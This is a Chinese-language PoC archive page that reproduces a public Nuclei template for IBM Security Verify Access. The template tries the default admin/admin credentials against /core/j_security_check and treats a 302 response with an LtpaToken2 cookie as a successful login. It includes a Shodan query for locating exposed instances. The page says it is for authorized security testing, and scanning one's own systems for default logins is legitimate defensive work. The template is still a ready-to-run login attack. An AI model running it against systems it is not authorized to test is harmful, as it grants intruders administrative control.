---
title: 'ibm-security-verify-default-login: IBM Security Verify Access - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: IBM Security Verify Access
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/ibm/ibm-security-verify-default-login.yaml
biupoc_url: https://poc.biu.life/ti/sIbSmBDaIT-BRXXnDoL6uwlzaOdlkW_J91fM5NBAdKy27RwpGagWpURGSEL8CwbCz_zHuNsjp_KoDkFyF_RE2lqvy7pDcsFi99Rl9gHugPLUH_jyf2cu
references:
- https://www.ibm.com/docs/en/security-verify?topic=verify-accessing
- https://www.ibm.com/docs/en/security-verify?topic=launchpad-accessing-verify
- https://www.ibm.com/docs/en/zma/2.2.0?topic=guide-logging-in-security-verify-access
- https://www.ibm.com/docs/en/sia?topic=cap-user-entry-attributes-default-security-verify-access-configurations
- https://community.ibm.com/community/user/discussion/admin-default-password-not-working
- https://s4e.io/tools/ibm-security-verify-access-default-login-detection-scanner
- https://www.ibm.com/docs/en/security-verify?topic=security-managing-sign-in-options
- https://www.ibm.com/products/verify
- https://www.ibm.com/support/pages/ibm-verify-user-guide
- https://www.ibm.com/docs/en/powersc-mfa/2.2.0?topic=methods-configure-security-verify-access-authentication
---

# ibm-security-verify-default-login: IBM Security Verify Access - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/sIbSmBDaIT-BRXXnDoL6uwlzaOdlkW_J91fM5NBAdKy27RwpGagWpURGSEL8CwbCz_zHuNsjp_KoDkFyF_RE2lqvy7pDcsFi99Rl9gHugPLUH_jyf2cu) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：IBM Security Verify Access
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

IBM Security Verify Access default admin credentials were discovered. An unauthenticated, remote attacker can exploit this gain privileged or administrator access to the system.

## PoC

```yaml
id: ibm-security-verify-default-login

info:
  name: IBM Security Verify Access - Default Login
  author: johnk3r
  severity: high
  description: |
    IBM Security Verify Access default admin credentials were discovered. An unauthenticated, remote attacker can exploit this gain privileged or administrator access to the system.
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    verified: true
    max-request: 2
    shodan-query: title:"IBM Security Verify Access"
  tags: ibm,default-login,vuln

http:
  - raw:
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}

      - |
        POST /core/j_security_check HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        j_username={{username}}&j_password={{password}}&commit=&locale=en&_method=PUT

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - admin

    matchers:
      - type: dsl
        dsl:
          - "len(body) == 0"
          - "status_code == 302"
          - "contains(set_cookie, 'LtpaToken2')"
        condition: and
# digest: 4a0a00473045022014f656da3cb74d5d1beba2f618e1e7c8ee04615dfda27107f0ed9a5a270ad43d02210090e034d695d1e01b179ea22ed93a32a610a4d23738ba73e182bf7ce5bc814ecd:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ibm-security-verify-default-login-ibm-security-verify-access-default-login.yaml`](../../pocs/2025/2025_ibm-security-verify-default-login-ibm-security-verify-access-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/ibm/ibm-security-verify-default-login.yaml
- https://www.ibm.com/docs/en/security-verify?topic=verify-accessing
- https://www.ibm.com/docs/en/security-verify?topic=launchpad-accessing-verify
- https://www.ibm.com/docs/en/zma/2.2.0?topic=guide-logging-in-security-verify-access
- https://www.ibm.com/docs/en/sia?topic=cap-user-entry-attributes-default-security-verify-access-configurations
- https://community.ibm.com/community/user/discussion/admin-default-password-not-working
- https://s4e.io/tools/ibm-security-verify-access-default-login-detection-scanner
- https://www.ibm.com/docs/en/security-verify?topic=security-managing-sign-in-options
- https://www.ibm.com/products/verify
- https://www.ibm.com/support/pages/ibm-verify-user-guide
- https://www.ibm.com/docs/en/powersc-mfa/2.2.0?topic=methods-configure-security-verify-access-authentication
